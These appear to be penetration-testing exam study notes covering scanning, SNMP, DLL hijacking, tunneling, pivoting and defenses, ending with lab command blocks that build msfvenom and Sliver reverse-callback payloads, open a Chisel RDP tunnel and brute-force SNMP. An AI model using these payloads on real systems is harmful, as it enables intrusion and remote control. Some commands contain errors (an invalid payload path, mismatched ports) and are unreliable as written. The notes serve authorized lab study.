**NPT**-authorized security testing process that **simulates real-world cyberattacks to identify vulnerabilities** and security weaknesses in a computer network.

**Host-Only networking** is a virtual network configuration that creates an isolated network between the host computer and virtual machines.
| Feature | NAT | Bridged | Host-Only |
|---|---|---|---|
| Network access | External network through host | Direct physical network | Isolated virtual network |
| Internet access | Yes | Yes | Normally no |
| Physical LAN access | Limited inbound access | Direct access | No direct access |
| Security | Moderate | Lower isolation | High isolation |
| Main purpose | Internet access | Network connectivity | Security testing |

Aggressive scanning (-A) performs multiple types of information gathering in one scan.
Functions:
- Operating System Detection.
- Service Version Detection.
- Default NSE Script Scanning.
- Traceroute Information.

TCP Connect Scan (-sT, Does not require raw-packet privileges) If Connection fails:
- Closed port replies with RST
- If no reply arrives before the timeout, Nmap marks the port filtered

**Simple Network Management Protocol (SNMP)** is an application-layer protocol used to **monitor and manage network devices** such as routers, switches, servers and printers.
| Feature | SNMPv1 | SNMPv2c | SNMPv3 |
|---|---|---|---|
| Authentication | Community string | Community string | User-based |
| Encryption | No | No | Yes |
| Integrity | No cryptographic protection | No cryptographic protection | Yes |
| Security | Low | Low | High |
| Performance | Basic | Improved | Improved |
| Access Control | Limited | Limited | Advanced |

Securing Corporate SNMP Deployments:
- SNMPv3 authPriv: authentication and encryption
- ACLs: Allow requests only from trusted IP addresses
- Management VLAN: Separate SNMP traffic from normal user traffic
- Enable Logging and Monitoring
- Disable SNMP on devices that do not require monitoring

Brute Force Tools:
| Tool | Main Purpose |
|---|---|
| Hydra | Online password testing |
| Medusa | Parallel login testing |
| Ncrack | Network authentication testing |
| Metasploit | Exploitation and security testing framework |

Prevention of SSH Brute-Force Attacks:
- Key-Based Authentication
- Multi-Factor Authentication (MFA)
- Fail2Ban
- Firewall Restrictions
- VPN Access
- Continuous Monitoring

Windows 7 Exploitation Workflow Using Reverse HTTP Payload:
Main Tools:
1. msfvenom: Used to generate custom penetration-testing payloads.
2. Metasploit Framework: Used to configure listeners and manage testing sessions.
Workflow:
1. Identify the Target
2. Understand Payload Configuration(Payload Type, LHOST, LPORT)
3. Payload Generation
4. Configure Metasploit(Start msfconsole, Select the multi/handler module, Configure the matching payload type, Set the listener address and port)
5. Establish the Testing Session

| Feature | Reverse TCP | Reverse HTTPS |
|---|---|---|
| Protocol | TCP | HTTPS |
| Encryption | Not provided by default | SSL/TLS |
| Common Port | 4444 | 443 |
| Traffic Inspection | Easier | More difficult |
| Communication | Direct TCP | HTTPS-based |
| Firewall Filtering | Depends on rules | May use permitted HTTPS traffic |

Security Risks of Improperly Exposed Ports:
- Unauthorized Access
- Brute-Force Attacks
- Vulnerability Exploitation
- Data Theft
- Denial-of-Service Attacks


# SNMP Enumeration
SNMP (Simple Network Management Protocol) enumeration is used to collect information about network devices such as routers, switches and servers. It may reveal **Network interfaces and IP addresses**, **Routing information**, **Device details and system information**.

# DLL hijacking
An attack in which attacker stores a malicious dll file in the earlier path based on the application's search order and the malicious dll file gets executed with the trusted application's privilege.

# HTTP Tunneling
Encapsulates other traffic inside HTTP/HTTPS.	
Detection Mechanisms:
1. Deep Packet Inspection (DPI): Examines network traffic for suspicious patterns where inspection is permitted.
2. Proxy Monitoring: Monitors unusual web requests and destinations.
3. DNS Monitoring: Identifies suspicious domain queries.
4. Network Traffic Analysis: Detects abnormal communication patterns.
5. SIEM: Correlates logs from different security devices.

# Network pivoting 
An attacker uses an intermediate compromised machine to access another network.

# NAC (Network Access Control) 
A security technology that controls which devices can connect to an organization's network.
How NAC prevents pivoting:
- Restricts access based on user and device identity.
- Limits communication between unauthorized devices.
- Can isolate compromised systems.
- Applies network access policies.

# SOCKS proxy 
**Dynamic Port Forwarding allows network traffic to pass through another system**. In an authorized penetration-testing laboratory, Metasploit can use a compromised lab machine as a pivot point to reach an isolated internal network.

# PowerShell Execution Policy 
A feature that controls the conditions under which PowerShell scripts can run. e.g., Restricted, AllSigned, RemoteSigned, Unrestricted. Execution Policy is designed mainly to prevent accidental script execution, not to prevent determined attackers from executing malicious code.

# Micro-segmentation 
A security technique that divides a network into very small, **isolated segments and applies individual access-control policies to each segment**.

# Certutil 
A Windows command-line utility used for certificate management and related operations.

# LOLBin(Living Off the Land Binary)
It refers to legitimate operating-system tools that attackers may misuse for malicious purposes.

# Sysmon Event ID 3
Network Connection records network connections made by processes.

# Sysmon Event ID 4688 
A new process has been created,
Security Importance:
- Helps identify suspicious program execution.
- Detects unexpected administrative tools.
- Helps investigate privilege escalation.
- Allows security analysts to trace suspicious process activity.

# Local port forwarding 
allows a user to access a remote service through a port on their local machine.

# Remote port forwarding 
exposes a service from the local side through a port on the remote SSH server.
| Local Port Forwarding | Remote Port Forwarding |
|---|---|
| Uses `-L` in SSH. | Uses `-R` in SSH. |
| Creates a listening port on the local machine. | Creates a listening port on the remote machine. |
| Forwards traffic towards a remote destination. | Forwards incoming remote traffic towards a local-side destination. |
| Useful for accessing remote internal services. | Useful for making a local service accessible through a remote server. |

# Object Manager 
Helps manage the corresponding object and its access. When an application opens a file, Windows creates or provides a handle that allows the application to access that file.
Main Functions:
1. Creates and manages system objects.
2. Maintains object names and directories.
3. Controls object handles.
4. Manages object security and access permissions.
5. Handles object references and resource management.

# BITS (Background Intelligent Transfer Service) 
A Windows service used to transfer files between computers in the background.
Why attackers misuse BITS:
1. It supports background file transfers.
2. Transfers can continue even when applications are closed.
3. It can operate using normal Windows service mechanisms.
4. Attackers may abuse BITS jobs to download malicious files.
5. Unauthorized BITS jobs can help maintain access or persistence.

# Dirty COW (Copy-On-Write) 
A privilege-escalation vulnerability discovered in the Linux kernel in 2016. Its root cause was a race condition in the kernel's Copy-On-Write (COW) memory-management mechanism.
Working:
1. Linux uses Copy-On-Write to avoid unnecessary memory duplication.
2. When a process attempts to modify shared memory, the kernel should create a private copy.
3. Due to a race condition, the kernel could incorrectly handle simultaneous memory operations.
4. This could allow an unprivileged user to modify read-only memory under certain conditions.


# Data exfiltration 
unauthorized transfer of files or sensitive information from a compromised system to another machine.
Three common methods are:
1. Netcat: Transfers data through TCP network connections.
2. HTTP/HTTPS: Transfers files through web-based communication.
3. SCP/SFTP: Transfers files using encrypted SSH-based communication.

# Bridged Networking 
A network configuration in virtualization where a virtual machine connects directly to the physical network through the host computer's network adapter.

| TCP SYN Scan | TCP Connect Scan |
|---|---|
| Uses the TCP three-way handshake partially. | Completes the full TCP three-way handshake. |
| Does not normally establish a complete connection. | Establishes a complete connection. |
| Also called a half-open scan. | Also called a full-connect scan. |
| Generally faster. | Generally slower. |
| Uses `-sS`. | Uses `-sT`. |
| Usually requires raw-packet privileges. | Can work without raw-packet privileges. |

# Reverse shell 
allows a remote system to initiate a connection back to another machine, through which commands may be communicated.
| Netcat | PowerShell TCP Socket |
|---|---|
| Uses the Netcat utility. | Uses built-in PowerShell networking capabilities. |
| Requires Netcat to be available. | Can use .NET TCP socket classes. |
| Supports network communication through TCP. | Supports TCP communication through native Windows functionality. |
| May be detected as an unauthorized network utility. | May be monitored through PowerShell logging and endpoint security. |

# WMIC (Windows Management Instrumentation Command-line) 
A Windows administration utility used to **retrieve system and service information.**
How it can be abused:
1. Identify services using WMIC.
2. Examine their executable paths.
3. Find paths containing spaces without quotation marks.
4. Check whether an earlier interpreted location is writable by an unprivileged user.
5. If exploitable, an attacker may place an unauthorized executable in that location.

# HAL
HAL stands for Hardware Abstraction Layer. It is a component of Windows that provides an interface between the operating system kernel and the computer hardware.
Main Functions:
1. Hides hardware-specific details from the operating system.
2. Provides a standard interface for hardware communication.
3. Helps Windows operate on different hardware platforms.
4. Manages hardware-related operations such as interrupts and input/output communication.

- NetBIOS: Reveals computer names and workgroups.
- SMB: Reveals shared folders, permissions and accessible resources.
- NFS: Reveals exported directories and their access permissions.

# Important concepts to memorize for the exam

| Topic | Remember |
|--------|--------|
| SMB | TCP 445 |
| NetBIOS Name Service | UDP 137 |
| SNMP | UDP 161 |
| NFS | TCP/UDP 2049 |
| HTTP | TCP 80 |
| HTTPS | TCP 443 |
| SSH | TCP 22 |
| Nmap `-sn` | Host discovery |
| Nmap `-sV` | Service/version detection |
| Nmap `-O` | OS detection |
| Nmap `-Pn` | Skip host discovery |
| Nmap `-p-` | All port Scan |
| Nmap `-A` (Aggressive Scan) | Service Banner, Authentication Requirements, Enables OS detection, version detection, script scanning and traceroute to collect detailed information about the target|
| DLL Hijacking | Malicious DLL loaded from an unsafe location |
| HTTP Tunneling | Carries other traffic through HTTP/HTTPS |
| Lateral Movement | Moving from one compromised system to another |

# Defense for Port Forwarding and Lateral Movement if a system gets compromised
- Firewall Rules: Block unnecessary incoming and outgoing connections.
- Network Segmentation: Separate critical systems into different network zones.
- Access Control: Apply least-privilege permissions.
- Monitoring: Monitor unusual network connections and port-forwarding activities.
- MFA: Implement Multi-Factor Authentication for remote access.
- Regular Auditing: Identify and remove unnecessary port-forwarding rules.

# Legacy FTP alternatives
| Protocol | Purpose |
|---|---|
| SFTP | Secure file transfer over SSH |
| FTPS | FTP secured using TLS encryption |
| SCP | Secure file copying over SSH |

# Metasploit-based workflow to set up a SOCKS proxy and pivot into an internal network:
One Windows machine that is connected to both networks your and company's network.
1. Initial Access: Establish a test session with the compromised windows machine.
2. Network Discovery: Identify the internal network accessible through that machine.
3. SOCKS Proxy Setup: Configure a SOCKS proxy through Metasploit session.
4. Traffic Routing: Configure tools to communicate through the proxy.
5. Internal Enumeration: Identify internal hosts and services.
6. Documentation: Record the discovered systems and security weaknesses.

# Three Primary Zones:
1. External Zone: The untrusted network, usually the internet.
2. DMZ (Demilitarized Zone): A separate network **containing publicly accessible services** such as web and mail servers.
3. Internal Zone: The trusted private network containing sensitive systems, databases and organizational resources.

# cron
*/15 9-17 * * 1-5
| Field | Value | Meaning |
|---|---|---|
| Minute | `*/15` | Every 15 minutes |
| Hour | `9-17` | From 9 AM to 5 PM |
| Day of Month | `*` | Every day |
| Month | `*` | Every month |
| Day of Week | `1-5` | Monday to Friday |

# Important NetBIOS Ports:
| Port | Protocol | Purpose |
|---|---|---|
| 137 | UDP | NetBIOS Name Service |
| 138 | UDP | NetBIOS Datagram Service |
| 139 | TCP | NetBIOS Session Service |

---
# M3

Standard DLL Search Order:
- Application Directory
- System Directory
- 16-bit System Directory
- Windows Directory
- Current Working Directory
- PATH Environment Variable

NetBIOS
- Name Service(UDP Port 137, Converts computer names into IP addresses)
- Datagram Service(UDP Port 138, Provides connectionless communication)
- Session Service(TCP Port 139, Provides reliable, connection-oriented communication)

Security Weaknesses of Legacy NetBIOS Communication:
- Information Leakage
- No Encryption
- NBNS Poisoning
- Unauthorized Access
- Internal Reconnaissance

Functions of HAL:(Hardware Abstraction Layer (HAL) is a component of Windows that separates the operating system kernel from hardware-specific details.)
- Hardware Independence
- Processor Communication
- Memory Management Support
- Input/Output Operations
- System Compatibility




```
SNMP
Win7 Control Panel>On WMI SNMP provider under SNMP, run(services.msc)>add community strings public,private
Kali nmap -sV -p161-162 -sU <windows_IP>
nmap --script=snmp-brute.nse <Windows_IP> -p161 -sU 
snmpcheck -c private <windows_IP>
snmpset -v1 -c private <windows_IP> 1.3.6.1.2.1.1.5.0 s "r2" 
msfconsole>search snmp login> use 4> set RHOSTS <windows_IP>> set PASSWORD public> run
```

```
HTTP Tunneling
Install Chisel on Kali, Windows
kali:chisel server -p 9090 --reverse
windows:.\chisel.exe client <Kali_IP>:9090 R:3389:127.0.0.1:3389
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name "fDenyTSConnections" -Value 0
Kali:sudo apt install remmina
Add new connection profile on Remmina and connect.
```

```
Custom Payload
apt install sliver, sliver-server, mtls --lhost <kali_IP> --lport 7575, generate --mtls 192.168.231.159:7575 --os windows --arch amd64 --name virus --save /home/kali/Desktop, python3 -m http.server, download and run on windows, use <ID> to get shell
Using msfvenom -p windows/64x/meterpreter/reverse_tcp LHOST=<Kali_IP> LPORT=443 -f exe -o name.exe, download on windows, on kali use exploit/multi/handler, set payload windows/64x/meterpreter/reverse_tcp, set LHOST<KALIIP>, set LPORT 4444, run
```

```
NetBIOS Enumeration(Kali, Metasploitable2)
nmblookup -A <metasploitable_IP>
nbtscan <metasploitable_IP> <CIDR Value>
NFS Enumeration
nmap -sV -p111,2049 <target_IP>
ls -l /usr/share/nmap/scripts | grep nfs
```

